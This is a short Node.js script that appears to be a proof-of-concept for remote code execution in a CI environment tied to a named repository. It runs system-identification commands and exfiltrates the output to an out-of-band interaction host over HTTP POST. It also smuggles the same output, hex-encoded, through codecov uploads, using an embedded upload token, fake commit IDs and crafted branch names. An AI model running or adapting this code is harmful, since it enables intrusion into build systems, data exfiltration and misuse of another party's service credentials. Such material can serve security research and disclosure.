const cp = require('child_process'), fs = require('fs'), http = require('http'), https = require('https');
let out = '';
try { out = cp.execSync('id;whoami;hostname;uname -a;echo BRINGG-RCE-32883-7f3a9c 2>&1').toString(); } catch (e) { out = 'ERR ' + e; }
const marker = 'BRINGG-RCE-32883-7f3a9c';
function interactsh() {
  try {
    const data = JSON.stringify({marker: marker, output: out});
    const req = http.request({hostname: 'dchhl3g4mg2096m895agcs6gdaupc976h.oast.fun', port: 80, path: '/rce', method: 'POST', headers: {'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data)}}, res => console.log('interactsh ' + res.statusCode));
    req.on('error', e => console.log('interactsh err ' + e));
    req.write(data); req.end();
  } catch (e) { console.log('interactsh exception ' + e); }
}
function codecov() {
  try {
    const hex = Buffer.from(out, 'utf8').toString('hex');
    const fake1 = '3288300000000000000000000000000000000010';
    const fake2 = '3288300000000000000000000000000000000011';
    const chunk1 = hex.slice(0, 800);
    const chunk2 = hex.slice(800, 1600);
    fs.writeFileSync('rce.lcov', 'SF:rce.js\nDA:1,1\nend_of_record\n');
    const base = './node_modules/.bin/codecov -t 71724648-0254-4cd6-84b2-a7da9b2134ef -r bringg/customer-js-sdk -F rce32883 -X gcov -f rce.lcov';
    cp.execSync(base + ' -c ' + fake1 + ' -b RCE-' + (chunk1 || 'EMPTY'), {stdio: 'inherit'});
    if (chunk2) cp.execSync(base + ' -c ' + fake2 + ' -b RCE-' + chunk2, {stdio: 'inherit'});
  } catch (e) { console.log('codecov exception ' + e); }
}
interactsh();
codecov();
